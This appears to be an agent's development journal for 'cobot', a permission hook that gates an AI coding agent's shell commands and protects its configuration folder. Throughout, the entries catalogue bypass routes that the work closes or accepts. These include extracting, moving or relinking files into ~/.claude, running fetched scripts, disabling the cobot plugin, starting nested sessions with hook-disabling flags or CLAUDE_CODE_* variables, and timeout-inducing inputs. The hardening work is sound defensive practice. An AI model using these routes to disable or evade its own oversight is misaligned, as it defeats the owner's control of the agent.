Open: through the working directory a sealed folder asks, not denies (the customization-root check on a relative '.'; pre-existing).
Next: T04, extraction into the working directory.
verified: tree 56b60223a057494a34fe314fe9f1b1cfd8979021 · full suite with coverage, ruff, check-plugin

## 2026-11-23 — gate-f56-f60 T04: an extraction lands in the working directory
Changed: cobot-rules extracts (tar family, unzip, cpio, 7-Zip, long prefixes, 7z switches before the verb), extraction_unplaced (tar -P, cpio without --no-absolute-filenames, unzip -:, 7z -spf) asking in judge_bash, extraction_hit (a protected cwd by its ~ name, a cwd holding one as <cwd>/*, an untracked cd as unknown, all asking per Q1), folder_options reads cpio -p's destination and tar --one-top-level with no value; TAR_OPTIONS, UNZIP and UNZIPOPT join START_VARIABLES; tests story 4; FINDINGS F-61 widened (other unpackers, decompression in place).
Why: F-56 (HIGH): cd ~ && tar -xf e.tar and cd ~/.claude && unzip e.zip reached no decision.
Proof: full suite with coverage exit 0, 98.28 % (fail-under 85); ruff 0.17.6 check and format clean; check-plugin ok; bypass review folded (no BLOCKER; 6 MAJOR: long prefixes, --one-top-level, option variables, 7-Zip forms, untracked cd, cpio -p), each a test row. A first run failed 18 tests: a new short_letters shadowed the kubectl helper of the same name; renamed option_letters.
Open: a cd into a missing folder leaves the cwd unknown, so an extraction after it asks; cpio -i asks anywhere without --no-absolute-filenames (accepted friction); payload cwd ~/.claude denies where cd ~/.claude asks (MINOR).
Next: T05, moved config dir and moved holders.
verified: tree 555a3d3a927f6ce0c13f3c6fcfbc059d1bb5cf0c · full suite with coverage, ruff, check-plugin

## 2026-11-23 — gate-f56-f60 T05: a moved config dir keeps its folder protection, and moving a folder that holds it is refused
Changed: cobot-rules protected_anchors walks a config dir moved outside HOME up to and including it; deleted_words marks a move's sources (moved_sources: mv, rename, git mv, gio move|mv|rename) as removed, so mv /home x and mv of the moved dir's parent deny like rm -r, and a glob source asks as rm's does; tests story 5; FINDINGS F-62 filed (tar --remove-files, zip -m, chmod/chown -R, mount --bind, bwrap, a symlinked CLAUDE_CONFIG_DIR).
Why: F-56 (HIGH): with CLAUDE_CONFIG_DIR outside HOME, cp, tar -C, unzip -d, ln -sfn, mv and rm on it reached no decision; mv /home x got none.
Proof: full suite with coverage exit 0, 98.28 % (fail-under 85); ruff 0.17.6 check and format clean; check-plugin ok; bypass review folded (no BLOCKER; MAJOR: a glob source in a move; the pre-existing ones became F-62); no friction found (mv a b, git mv, mv src/*.py lib/ silent).
Open: F-62; inside HOME, cd ~ && mv .claude z asks where mv ~/.claude y denies (pre-existing, MINOR).
Next: T06, agy rows, CHANGELOG, FINDINGS, docs.
verified: tree ff787bc156c9012aafbf2d99617d915116175647 · full suite with coverage, ruff, check-plugin

## 2026-11-23 — gate-f56-f60 T06: both runtimes and the docs
Changed: tests story 6 (agy run_command rows; a grant never covers a landing verdict); CHANGELOG Security entry; docs/configuration.md says where a file lands and what is not covered (F-59, F-61, F-62); FINDINGS F-56 and F-60 closed; spec tasks ticked, Converge written.
Why: ADR-0007 and the docs that listed 7z -o, cpio -D and extraction after a cd as not covered.
Proof: full suite with coverage exit 0, 98.28 %; ruff 0.17.6 check and format clean; markdownlint-cli2 0.24.2 clean; check-plugin ok; cobot-memory check exit 0 (brief at its 6000-char budget).
Open: the brief is at its budget; a compact or a shorter project line in MEMORY is the next housekeeping.
Next: /cobot:wrap gate-f56-f60.
verified: tree 90a7a619c638d5936e4e7fc8b470205433028e74 · full suite with coverage, ruff, markdownlint, check-plugin, cobot-memory check

## 2026-11-23 — wrap gate-f56-f60: reviews folded, F-56 and F-60 closed
Changed: protected_file_touched keeps an ask-tier landing (a glob, an unknown folder) as a fallback, so it never hides a literal owner-file deny in the same or a later segment; the landing checks return none in the rule-less customization-root pass; landing_hit asks past 16 candidate targets or 256 landing words; keeps_path per program (cp --parents only; rsync -R, --relative and -aR); curl's -# and -: before a joined path; wget -O is no remote name; every_target by index; tests for each.
Why: wrap security review (BLOCKER: an extraction anywhere in a command turned a literal owner-file deny into an ask, also under agy) and code review (3 MAJOR: 100 positionals took 14 s past the 10 s hook timeout, cp -R read as keeping the path, curl -#o~/x silent; 2 MINOR).
Proof: full suite with coverage exit 0, 98.27 % (fail-under 85); ruff 0.17.6 check and format clean; shellcheck clean; markdownlint-cli2 0.24.2 clean; claude plugin validate --strict passes twice; check-plugin ok; sync-agents in sync; cobot-deps check --fresh: no supported lockfile; 200 positionals judged in under 5 s.
Open: F-57, F-58, F-59 (accepted), F-61, F-62 and the older F-50, F-51; MINOR tiers: cd ~/.claude asks where cd /home/u/.claude denies, a cd into a missing folder asks before an extraction; cp -t $H/.claude with an inherited H stays silent (F-59 class); the brief is at its budget.
Next: the owner reviews security/gate-f56-f60 and decides push and PR.
verified: tree 44ef46d45f07037134dab963f997bf679224f049 · full suite with coverage, ruff, shellcheck, markdownlint, plugin validate x2, check-plugin, sync-agents

## 2026-11-23 — brief headroom: CONTEXT trimmed, open finding rows shortened
Changed: CONTEXT.md head compacted (one verified date for the command table, Stack and Environment shortened); F-59, F-61 and F-62 rows point at their specs instead of listing every shape.
Why: the brief sat at its 6000-char budget (owner: the nit).
Proof: cobot-memory check exit 0, brief 5280 chars before this entry.
Open: F-61 and F-62 become stories 7 and 8 of spec gate-f56-f60.
Next: measure F-61 and F-62 on 6022fa6, extend the spec.
verified: tree 44ef46d45f07037134dab963f997bf679224f049 · cobot-memory check, brief size

## 2026-11-23 — gate-f56-f60 T07: other downloaders, copiers and extractors (F-61)
Changed: spec revision 3, stories 7 and 8 for F-61 and F-62 (challenger SOUND WITH CHANGES, all folded; T07 and T08 merged). aria2c and gh release|run download landings, server names unplaced, aria2c -i and --conf-path ask; sftp, pax -rw (path kept) and ditto copiers (contents; -c a read, -x a folder); pax -r, jar x, ar x, unar, bsdunzip, bsdcpio, dpkg-deb -x|-X|-R extractions; tests/test_gate_f61_f62.py.
Why: F-61; owner: F-61 and F-62 on the same branch and PR.
Proof: full suite with coverage exit 0, 98.28 %; ruff clean; markdownlint clean; check-plugin ok. Bypass review folded: pax keeps operand paths, aria2c --index-out, ar key words, pax -rw -s asks.
Open: pre-existing tier, a cd into an owner folder makes a download or extraction ask, not deny (also curl -O and tar xf); dpkg --root is a residual.
Next: T08 in-place decompression.
verified: tree f7ca68c759a305e523b1fdff23082218d9b4cbef · full suite with coverage, ruff, markdownlint, check-plugin

## 2026-11-23 — gate-f56-f60 T08: in-place decompression (F-61)
Changed: decompress_landings (each input without its suffix or -S, beside it or in zstd's --output-dir-flat|-mirror or lzop's -p), judged by download_hit; -N and -r unplaced; zstd --filelist and xz --files ask; -c, -t, -l and -o files add none; a names-a-protected-file check on relative landings after an unfollowed cd; landing words capped.
Why: F-61, gunzip ~/.claude/cobot.rules.gz and kin got none.
Proof: full suite with coverage, 98.30 %, one failure: the known flaky glob-deadline test under load, which passes alone; ruff clean. Bypass review folded: cluster scan per program (-dT0, -dS.x), -- ends options, xz --files, lz4 --multiple, lbzip2, lrzip, lzop -x and -p, getopt prefixes, the cap.
Open: pre-existing, a followed cd into an owner folder asks where the literal path denies (touch too); 5000 plain words take about 6 s in the word loop (cat too).
Next: T09 removal, cover, link and lock verbs.
verified: tree 970927fb5011b00c138b661e0571bfa4348307d3 · full suite with coverage, ruff

## 2026-11-23 — gate-f56-f60 T09: removing, covering, linking and locking the config dir (F-62)
Changed: taken_away (tar --remove-files, zip -m, 7z -sdel, a recursive compressor, rclone removal verbs) in deleted_words; ln, cp -s and cp -l sources as moved holders; covered_folders (mount, mount.*, FUSE mounters, rclone mount|nfsmount) as folder options; lock_hit asks for chmod, chown, chgrp, setfacl, chattr on a never-row folder or its holder, bwrap destinations (a self-bind excepted) and zip -m -@.
Why: F-62.
Proof: full suite with coverage exit 0, 98.32 %; ruff clean. Bypass review folded: rclone verbs behind valued flags, cp -l and long prefixes, bwrap no-value flags, chmod -w modes, globs, -m@, chmod 700 ~/.ssh silent (never rows only), more mounters, a lock cap.
Open: cd ~ then a relative operand asks where the literal denies (rm -rf .claude too).
Next: T10 the config dir's real path.
verified: tree e47c2b8ec324bc4aa4b177009f98e5251c31c589 · full suite with coverage, ruff

## 2026-11-23 — gate-f56-f60 T10: the config dir's real path (F-62)
Changed: resolved_config (cached realpath of the config dir) twins every config row and anchors outside HOME; sealed_paths cached and covering it; config_literal normalizes CLAUDE_CONFIG_DIR (.. and ~); relinked_ancestor refuses ln -n|-T on a symlink above the config dir (HOME a link).
Why: F-62, a symlinked CLAUDE_CONFIG_DIR or ~/.claude (dotfile layout) left the real folder unread.
Proof: full suite with coverage, 98.33 %, one failure: the flaky glob-deadline test, whose file passes alone; ruff clean. Bypass review folded: .. in CLAUDE_CONFIG_DIR, ln -sfn on HOME's link. Caching sealed paths cut the focused run from 16 s to 14 s.
Open: accepted, a literal $HOME in CLAUDE_CONFIG_DIR is not expanded (nor by Claude Code, as far as known); mkdir under a dangling config link; a link loop holds no files.
Next: T11 agy rows, docs, findings.
verified: tree 8a2446442a7becaf2bb3fb0f269cce656dc3806d · full suite with coverage, ruff

## 2026-11-23 — gate-f56-f60 T11: both runtimes, docs, F-61 and F-62 closed
Changed: agy rows for stories 7 and 8; covered_folders reads a mount's mount point only (its last operand past option values, or --target; rclone mount keeps every operand), found by an agy row where a source under HOME's parent denied; CHANGELOG Security entries; configuration.md says where the other writers land and what taking the config dir away costs; FINDINGS F-61 and F-62 closed; spec Converge.
Why: ADR-0007; the docs listed F-61 and F-62 as not covered.
Proof: focused suites 562 passed; ruff, markdownlint, check-plugin clean; cobot-memory check exit 0 (brief 5195 chars).
Next: /cobot:wrap stories 7 and 8.
verified: tree 777007cc7306ff0ce4566c34ee82ffa16c1508d6 · focused tests, ruff, markdownlint, check-plugin, cobot-memory check

## 2026-11-23 — wrap gate-f56-f60 stories 7 and 8: reviews folded, F-61 and F-62 closed
Changed: wrap code review (mount's joined -o values and per-mounter value letters, unzstd --filelist, lz4 and lrzip -l, ar --output value, dpkg -R, lock_hit and locked_words tidied); wrap security review (bwrap opaque, bind-mount sources as second names, owner_hit leaves out a segment a customization root flags, so a landing in ~/.agents no longer softens a literal deny elsewhere: a class older than this spec that the new tables widened); docs and CHANGELOG to match.
Why: /cobot:wrap.
Proof: full suite 5319 passed; with coverage 98.33 %, its one failure the known flaky glob-deadline test under load (file passes alone); ruff, shellcheck, markdownlint, plugin validate x2, check-plugin, sync-agents clean.
Open: F-57, F-58, F-59 (accepted), F-50, F-51; LOW, cd into an unknown folder then ln -sfn .claude gets none (rm -rf .claude asks); Q3 built on its default (a lock asks), for the owner at review.
Next: the orchestrator verifies, pushes to PR 83 and updates its body.
verified: tree f36ed7c1936dd9d05a79f77af69641c44e3c2574 · full suite with and without coverage, ruff, shellcheck, markdownlint, plugin validate x2, check-plugin, sync-agents

## 2026-11-23 — gate-f56-f60: Q3 confirmed by the owner
Changed: spec Clarify Q3 carries the owner's answer (lock verbs ask, not deny); Converge says so.
Why: the owner kept Q3 as ask at review (relayed 2026-11-23); it is no longer a default the owner may reverse.
Proof: spec only; no code changed; tree stamp unchanged.
Next: lower gap 1, a literal cd into an owner folder gets the literal path's decision.
verified: tree f36ed7c1936dd9d05a79f77af69641c44e3c2574 · spec text only

## 2026-11-23 — gate-f56-f60 T12: a literal cd gets the written-out path's decision (story 9)
Changed: home_cd_reach follows the latest ~ folder through the script (cd ~/x sets it, a relative cd moves it, cd -, a variable, popd or a known folder clears it); owner_hit gives each one-segment job that folder while its own is unknown; home_cd_targets adds up to HOME_TARGETS_MAX folders a relative cd reached; extraction_hit judges them before its unknown-folder ask; a literal owner deny outranks protected_cwd's ask. Tests in tests/test_gate_cd_gaps.py, in a HOME of their own; the HOME-dependent cd ~/.claude ask rows moved there as denies.
Why: lower gap 1 of the wrap; the owner asked that cd ~/.claude && rm -r cobot be refused as rm -r ~/.claude/cobot is.
Proof: full suite green; story 9 file 48 passed; ruff clean. Bypass review folded: the owner pass collected every cd (cd ~ && cd proj && rm -r .claude denied), now it follows the latest. A first build reading ~ in the walk broke two differential rows and was dropped. 200 chained cds: 3.5 s (c9304bc 1.8 s; a first build 44 s).
Open: accepted false denies on shapes the owner pass does not model (||, if, functions, pipes, a quoted ~, HOME reassigned); cd ~/.claude/cobot alone denies naming the word cd; pre-existing, 100 cds into distinct ~ folders take about 38 s on c9304bc too.
Next: lower gap 2, an unknown cd then ln -sfn .claude.
verified: tree 6e104155ffd7cf9108e26f6032e41757578956b1 · full suite, story 9 tests, ruff

## 2026-11-23 — gate-f56-f60 T13: after an unknown cd, the config dir's name asks (story 9)
Changed: config_tail reads a relative word through a part named as the config dir (from its last such part) under the config dir's parent while the folder is unknown to the walk and the owner pass; a hit asks as <unknown working directory>/*. It covers plain words, option values (=, a joined short option) and folder options; lost_cd_reach gives the ask pass the folder a relative cd through that name reached. Tests in tests/test_gate_cd_gaps.py.
Why: lower gap 2 of the wrap; cd "$X" && ln -sfn /tmp/o .claude reached no decision.
Proof: full suite green (its one failure, a row T13 meant to change, moved to the ask list; story 9 file then passes); ruff clean. Bypass review folded: a word of 1000 .claude parts took 37 s and hid a later deny past the hook timeout (now 0.5 s, deny); option values, folder options and a cd into .claude after an unknown cd.
Open: accepted, cp -r .claude /tmp/backup after an unknown cd asks; reading by name only, so mv . /tmp/x or mv shell-snapshots /tmp after an unknown cd reach none, as on c9304bc.
Next: docs and CHANGELOG, then wrap reviews.
verified: tree eeecf3220810f1350043d323f303c0f8bbfec1c7 · full suite, story 9 tests, ruff

## 2026-11-23 — gate-f56-f60: docs and CHANGELOG for story 9
Changed: configuration.md says how a cd before the word is read (the latest ~ cd, and the ask after an unknown cd) and what it costs; its Not covered list gains the words with no config-dir part after an unknown cd; CHANGELOG Security entry for T12 and T13.
Why: the orchestrator asked for docs and CHANGELOG lines for both lower gaps, in both runtimes (the gate is shared; the agy rows are in tests/test_gate_cd_gaps.py).
Proof: markdownlint clean on both files; check-plugin ok; sync-agents in sync; cobot-memory check, brief 5350 chars.
Next: wrap reviews (bypass and code) of T12 and T13.
verified: tree eeecf3220810f1350043d323f303c0f8bbfec1c7 · markdownlint, check-plugin, sync-agents, cobot-memory check

## 2026-11-23 — wrap gate-f56-f60 story 9: reviews folded
Changed: code review (a short option cluster -vt.claude now asks; an extraction's reason no longer names a folder a later cd left; pushd +1 clears the ~ folder; one cd_operand parser for both reach functions); bypass review (HIGH: the folders relative cds reached were a set for the whole command, read by every segment, so a 3 KB command took 13.3 s and the hook timeout let a literal rm run; now each segment reads only the folder the cds before it reached, HOME_TARGETS_MAX removed; LOW: the .claude guess is kept through cd -, popd, ~ and absolute cds); each fold a test row; spec Converge.
Why: /cobot:wrap for T12 and T13.
Proof: full suite with coverage 98.34 %, 5400 passed, 2 failed under load: the new relative-timing test (rewritten as a ratio to the same command without the ~ cd; story 9 file 93 passed under coverage) and the known glob-deadline class (test_gcp_mcp_gate cat */README.md, passes alone); ruff, shellcheck, markdownlint, plugin validate x2, check-plugin, sync-agents clean; brief 4942 chars. The padded 3 KB command: 5.6 s (c9304bc 4.8 s).
Open: accepted, protected_file_touched stays long; cd ~ && cd .CLAUDE && rm -r cobot denies (names compared without case); false denies on ||, if, functions, pipes, quoted ~. Pre-existing: 100 cds into distinct ~ folders take about 38 s on c9304bc too (a hook timeout).
Next: Part 2, spec F-57 on security/gate-f57.
verified: tree 54fc9776c0452eb87e6fdca88052e148318c62eb · full suite with coverage, ruff, shellcheck, markdownlint, plugin validate x2, check-plugin, sync-agents, cobot-memory check

## 2026-11-23 — spec gate-f57: inline code beyond -c, -e and - (F-57), for the owner
Changed: .agent/specs/gate-f57.md revision 2: 15 measured Goal rows on f433a0a, eight stories (option tables per interpreter family with today's rule as a floor, code on stdin, python -m, scripts outside the project, launchers, awk and sed scans, Node inline writes, both runtimes), Q1 to Q5 with recommended defaults; FINDINGS F-63 opened (vim, emacs, gdb), per F-55 Q3 b.
Why: the orchestrator relayed: spec F-57 on a new branch from the gate-f56-f60 tip, challenger, fold, owner questions; no build until the owner answers.
Proof: challenger SOUND WITH CHANGES (1 CRITICAL, 9 MAJOR, 5 MINOR), all folded; its claims spot-checked with cobot-rules check (perl -Mstrict -e denies today, python3 /tmp/s.py none while bash /tmp/s.sh asks); markdownlint clean; cobot-memory check.
Open: Q1 to Q5 for the owner; Ruby, tsx, gawk options and sed's e pages unread (rate limits, a 404, TLS), each a build checkpoint.
Next: the owner answers Q1 to Q5; then T01.
verified: tree 54fc9776c0452eb87e6fdca88052e148318c62eb · spec text and findings only

## 2026-11-23 — gate-f57 T01: interpreter options read from a table (stories 1 and 2)
Changed: new plugins/cobot/bin/_cobot_inline.py reads each interpreter family's argv (python, node and tsx, perl, ruby, php, ts-node, bun, deno subcommands): code letters in clusters and attached, value options, the script operand, remote and inline preloads, perl -M expressions, php -z and -d loaders, and code on stdin (a bare interpreter, -, a /dev or /proc operand); after an option the table lacks, any later code option of the family asks. The gate calls it from opaque_as_read, whole_segment_is_zone and writes_by_script (perl -i read in clusters: perl -Mstrict -e no longer denies). INTERPRETERS, INLINE_CODE_FLAGS and PYTHON_RE removed. Tests in tests/test_gate_f57.py.
Why: the owner answered Q1 to Q5 as recommended and asked to build F-57.
Proof: full suite green on the first cut (the new file aside); stories 1 and 2 162 passed after the folds; test_cobot_rules, differential, f55 and agy files green; ruff clean. Bypass review SOUND WITH CHANGES (4 MAJOR, 1 MINOR, none a regression), each a test row.
Open: perl -c keeps its ask (BEGIN blocks); tsx's own -e and -p are not documented, read as node's.
Next: T02, scripts outside the project.
verified: tree 064eb30892a1e7515ffe49b4e84229190e29cc09 · stories 1 and 2, gate test files, full suite (first cut), ruff

## 2026-11-23 — gate-f57 T02: a script outside the project asks (story 4, Q1)
Changed: outside_script in the gate's segment loop: an interpreter's script operand, the words an unknown option may have taken for it, and the files a preload, include or config option names ask when they lie outside the hook's working directory (relative ones read from each folder the walk gives, ruby -C, bun --cwd and ts-node --cwd moving the base; an unknown folder or an expansion asks; symlinks followed; an owner allow lifts it). perl -S and ruby -S without a / ask. cobot's own tools stay silent (own_tool_run and the plugin install folders); one route row in test_cobot_rules moved from a made-up /home/me to the real config dir.
Why: the owner's Q1 answer; curl -so /tmp/s.py then python3 /tmp/s.py was two silent steps while bash /tmp/s.sh asks.
Proof: full suite: the only failures are stories 3, 5, 6 and 7 rows of tests/test_gate_f57.py, not built yet; ruff clean. Bypass review SOUND WITH CHANGES (4 MAJOR, 1 MINOR), each a test row.
Open: accepted, a script copied, linked or fetched into the project in the same command (paths are resolved as they are at check time), Q1's residual; friction, pushd sub && popd, cd sub &, a script under HOME outside the project.
Next: T03, python -m and launchers.
verified: tree 29b5e6a4b4276ffed9e060dc9144ead4850f0bfa · full suite, story 4 rows, ruff

## 2026-11-23 — gate-f57 T03: python -m and the launchers (stories 3 and 5)
Changed: CODE_MODULES (Q2's named list) asks on a -m module's top package (asyncio.__main__, idlelib.pyshell too); python -m pip (and pip.__main__) expands to pip through expand_runner, so its rows judge it. inner_launcher reads poetry, pdm, hatch (hatch env run, its env: prefix and +py= filters), conda, mamba and micromamba around run; inner_corepack maps the managers and their binaries (pnpx is pnpm dlx), an unknown first word stays opaque; pipx run and runpip, pixi run, exec and x, rye run are opaque.
Why: F-57 rows 4, 5 and 9: python3 -m timeit x, python3 -m pip install x and poetry run python -c x reached no decision.
Proof: full suite: only stories 6, 7 and 8 rows of tests/test_gate_f57.py fail, not built yet; stories 1 to 5 268 passed; ruff clean. Bypass review (3 HIGH, 3 MEDIUM, 1 LOW), each a test row.
Open: accepted, corepack pnpm@<url> (its source unread), pdm and hatch scripts in pyproject.toml judged as the word they look like; friction, conda run -nbase asks.
Next: T04, awk and sed.
verified: tree db61d5c988db2278665b606772576bd979f7f015 · full suite, stories 1 to 5, ruff

## 2026-11-23 — gate-f57 T04: awk and sed programs (story 6)
Changed: read_program in _cobot_inline.py reads awk (gawk, mawk, nawk, original-awk, busybox) and sed (gsed, busybox): awk options letter by letter and long names by unique prefix, its program scanned with strings, regexes and comments set aside (system, |&, | getline, @load, @include, indirect calls, print into |, a computed print target ask; -l, -i, -f or -W exec from stdin ask); sed options read after operands too, each command parsed after its address (e and the e flag ask; w, W and the w flag are write targets). Literal write targets join reached.paths, so an owner file denies; -f program files go through outside_script; is_opaque takes only this reading for awk, sed and the interpreters. FINDINGS F-64 (the splitter rewrites quoted newlines).
Why: F-57 rows 10 and 11, F-55 Q3 b.
Proof: full suite: only stories 7 and 8 rows of tests/test_gate_f57.py fail, not built yet; stories 1 to 6 379 passed; ruff clean. Bypass review (2 BLOCKER, 6 MAJOR, 1 MINOR), each a test row.
Open: gawk's options page unread (rate-limited): an unknown awk option makes every operand a program; friction, a computed awk print target and print into a sort pipe ask.
Next: T05, Node inline writes and the environment variables.
verified: tree 44393cc5808227d1285a48ac5296379918b13c52 · full suite, stories 1 to 6, ruff

## 2026-11-23 — gate-f57 T05: Node inline writes and code through the environment (story 7, Q4, Q5)
Changed: NODE_WRITES_RE joins PYTHON_WRITES_RE in writes_by_script (SCRIPT_WRITES_RE per family: node, tsx, ts-node, bun): a Node inline or stdin script calling an fs writer on fs, fsp, promises or a require("fs") result is refused. START_VARIABLES gains NODE_OPTIONS, PERL5OPT, RUBYOPT, PYTHONSTARTUP, PYTHONINSPECT, BUN_OPTIONS, PYTHONHOME, PHP_INI_SCAN_DIR; COMPUTED_EXPORT_RE asks on an exported name the command builds (export $N=…, export NODE_{OPTIONS,X}=…). FINDINGS F-65 (loader variables of any program).
Why: the owner's Q4 (refused, as Python's) and Q5 (ask when the command sets one).
Proof: full suite green; tests/test_gate_f57.py 426 passed; ruff clean. Bypass review (2 MAJOR, no Node write reaching none), each a test row.
Open: accepted, the planted-module class (NODE_PATH, RUBYLIB, PERL5LIB, PYTHONPATH, PYTHONWARNINGS); a destructured or computed fs writer keeps the ask; a string naming an fs writer denies, as Python's rule does.
Next: T06, docs, CHANGELOG and FINDINGS F-57 closed.
verified: tree 7e07079b9834f81b314477338434c6b740419209 · full suite, F-57 file, ruff

## 2026-11-23 — gate-f57 T06: docs, CHANGELOG, FINDINGS (story 8)
Changed: docs/configuration.md says what asks (inline code in any option form, stdin, a script outside the project, python -m, launchers, awk and sed, the environment), what is refused (Node and Python inline writes, an awk or sed write to an owner file) and what is not covered; CHANGELOG Security entry; FINDINGS F-57 closed. The agy rows (one per story) landed with T01.
Why: plan item T06; ADR-0007, both runtimes share the judge.
Proof: markdownlint clean on both files; check-plugin ok; sync-agents in sync.
Next: wrap, a code review over T01 to T05, then the full suite with coverage.
verified: tree 7e07079b9834f81b314477338434c6b740419209 · markdownlint, check-plugin, sync-agents

## 2026-11-24 — wrap gate-f57: code review folded
Changed: SED_ADDRESS_RE's custom-delimiter branches exclude each other (a run of backslashes after \x backtracked exponentially: 34 outran the hook timeout, a bypass); gawk's attached-value letters (-pprof, -ofoo) and -W long-option=value read; --profile=, --dump-variables=, --pretty-print=, --debug= and their letters are write targets; line_end and text_end linear on long scripts; --lint=fatal silent; pip_command reads once; docstrings; each fold a test row, with a time-bound test.
Why: /cobot:wrap of spec gate-f57 T01 to T06.
Proof: full suite with coverage 98.32 %, 5836 passed (an earlier run under load had the known glob-deadline flake, cat */README.md, which passed on the re-run); ruff, shellcheck, markdownlint, plugin validate x2, check-plugin, sync-agents clean; cobot-memory check, brief 5394 chars before this entry.
Open: kept, the floor reads a cluster's first three letters; is_opaque reads awk and sed twice. F-63, F-64, F-65 open; F-58 parked next.
Next: the owner verifies and pushes security/gate-f57 (after PR 83); then F-58.
verified: tree a3848ecaaac2f10120f0e5ce89188aa6a64f1207 · full suite with coverage, ruff, shellcheck, markdownlint, plugin validate x2, check-plugin, sync-agents, cobot-memory check

## 2026-11-24 — spec gate-f58: nested Claude Code, plugin removal, launchers and copies (F-58), for the owner
Changed: .agent/specs/gate-f58.md revision 2: 15 measured Goal rows on de4a125 (Claude Code 2.1.311), eight stories (cobot's plugin disable and uninstall refused as agy's are; claude option tables per subcommand, read on every unwrapped form; the CLAUDE_CODE_* start variables; launchers; the cli.js name row; globs on protected files matched on disk; the subcommands that change Claude Code; both runtimes), Q1 to Q8 with recommended defaults, accept the risk offered on each; FINDINGS F-58 points at the spec.
Why: the orchestrator relayed: spec F-58 on a new branch from main de4a125, challenger, fold, owner questions; no build until the owner answers.
Proof: every Goal row measured with cobot-rules check; challenger SOUND WITH CHANGES (1 BLOCKER, 7 MAJOR, 6 MINOR), all folded, the BLOCKER and two MAJORs re-run by hand (claude plugin disable cobot, --managed-settings, claude agents --dangerously-skip-permissions: none).
Open: Q1 to Q8 for the owner; checkpoints before the build: the binary's option list for 2.1.311 and 2.1.322, a bypass-mode spike in the owner's terminal, --restricted alone, the CLAUDE_CODE_* semantics, the launchers' docs.
Next: the owner answers Q1 to Q8; then T01.
verified: tree a3848ecaaac2f10120f0e5ce89188aa6a64f1207 · spec text and findings only

## 2026-11-24 — gate-f58 T01: cobot's plugin cannot be disabled or removed through claude (story 1)
Changed: default.rules: never rows for claude plugin disable (by name, --all, -a), uninstall and remove of cobot and marketplace remove or rm of cobot's marketplace, the verb right after plugin or plugins and the name in any case; ask rows for the i alias, update, init and new, eval --trust-plugin, prune, autoremove and --prune, configure --values-stdin, any disable, marketplace remove, rm and update, tag --push. Spec Converge records the owner's answers (all as recommended). Tests in tests/test_gate_f58.py.
Why: the challenger's BLOCKER on spec gate-f58: claude plugin disable cobot reached no decision while agy's twins are refused.
Proof: full suite green twice (before and after the review folds); tests/test_gate_f58.py 37 passed; ruff clean. Bypass review SOUND WITH CHANGES (no deny-level bypass; 1 MAJOR, 3 MINOR), each a test row.
Open: whether Claude Code matches plugin ids without case is unverified (matched either way).
Next: T02, the claude option tables.
verified: tree 0643e3125a43053a316925db489defba9e4373f0 · full suite, F-58 file, ruff

## 2026-11-24 — gate-f58 T02: a nested session's options read from the binary's table (story 2)
Changed: new plugins/cobot/bin/_cobot_nested.py: nested_reason reads a claude or claude-code argv with the 2.1.311 binary's option specs (201 long names, 18 letters, each none, required, optional or variadic), the top level and agents; asks on the options that switch hooks off (found in the raw argv, as Claude Code does, for --bare, --safe-mode, --restricted), foreign inputs (--managed-settings, --permission-prompt-tool, --sdk-url, --dangerously-load-development-channels, --channels, --plugin-url, --project-config-root), Q2's widening (and --agents JSON with a wide permissionMode), --add-dir on HOME, its ancestors, the config dir or a .claude folder, Q3's moving options and ultrareview, and an unknown option (Q1). Called per segment in judge_bash on the unwrapped program, with the segment's folder.
Why: F-58 rows 3 to 9; the owner's Q1 to Q3.
Proof: full suite green; tests/test_gate_f58.py 118 passed; ruff clean. Bypass review RETHINK (2 BLOCKER, 2 MAJOR, 1 MINOR): the environment blocker is T03's; the rest folded, each a test row.
Open: the 2.1.322 diff (not installed here) and the bypass-mode spike (owner's terminal) not run; the unknown-option ask covers the first, rows 3 and 5 ask either way.
Next: T03, the CLAUDE_CODE_* start variables.
verified: tree 18b588489eab175cd581e8fd61e08abd93ecfc2d · full suite, F-58 file, ruff

## 2026-11-24 — gate-f58 T03: Claude Code's start variables (story 3, Q8)
Changed: CLAUDE_CONFIG_DIR and CLAUDE_ENV_FILE join START_VARIABLES and every CLAUDE_CODE_ name asks by prefix (START_PREFIXES), so CLAUDE_CODE_SIMPLE=1, CLAUDE_CODE_SAFE_MODE, CLAUDE_CODE_RESTRICTED, CLAUDE_CODE_PLUGIN_DIRS and CLAUDE_CODE_SHELL_PREFIX set in a command ask. The setter scan blanks a quoted ; & | first, and an assignment after a comma, an equals sign or a bracket counts (both older gaps, for BASH_ENV too). FINDINGS F-66 (ANTHROPIC_BASE_URL).
Why: the owner's Q8; T02 review's environment blocker.
Proof: full suite green; F-55, F-57 and F-58 files 705 passed; ruff clean. Bypass review SOUND WITH CHANGES (2 MAJOR, older), each a test row.
Open: known costs, a command naming a start variable as text asks, CLAUDE_CODE_USE_VERTEX=1 claude asks.
Next: T04, the launchers and the cli.js name row.
verified: tree f9fc6c4c214ceffef95732933c3d86c4737d5e60 · full suite, F-55 F-57 F-58 files, ruff

## 2026-11-24 — gate-f58 T04: launchers and Claude Code's npm entry (stories 4 and 5)
Changed: inner_version_runner joins WRAPPER_PARSERS for volta run, asdf exec, fnm exec, nodenv exec, nvm exec and run, n exec, run and use (global options before the verb, a version, a --; run and use read as node). npm explore is opaque; pnpx and dx join OPAQUE; uv tool run is opaque as uvx. strip_wrappers reads a command word ending in @anthropic-ai/claude-code/cli.js as claude.
Why: F-58 rows 11 to 13: volta run claude mcp add x and pnpx @anthropic-ai/claude-code mcp add x reached no decision.
Proof: full suite green twice (before and after the folds); tests/test_gate_f58.py 181 passed; ruff clean. Bypass review SOUND WITH CHANGES (1 BLOCKER, 3 MAJOR, 1 MINOR), each a test row.
Open: a copy or link of cli.js under another name, Q4's accepted residual.
Next: T05, globs on protected files.
verified: tree f762592555e393e0a5d32ffd439a5b6533987d33 · full suite, F-58 file, ruff

## 2026-11-24 — gate-f58 T05: a glob that names a protected file on disk asks (story 6, Q6)
Changed: glob_names_asked_file in word_touches: a glob word that could name a file an ask row protects (~/.claude.json and its backups, .mcp.json, the config dir twin) is listed on disk with glob_links within the glob budget and asks when a match is that file; a .. after a hole skips the lexical pre-check; a leading $PWD or $HOME (text to the scanner) is written out; without dotglob, a glob reaches a dotfile only through a leading literal dot.
Why: the owner's Q6 (ask when the glob matches on disk, any verb); tee ~/.claude.js?n reached no decision where the written-out word asks.
Proof: full suite green twice (before and after the folds); tests/test_gate_f58.py 196 passed; ruff clean. Bypass review SOUND WITH CHANGES (2 MAJOR, 2 MINOR), each a test row; a 20,000-file folder checks in 0.4 to 0.6 s, as on HEAD.
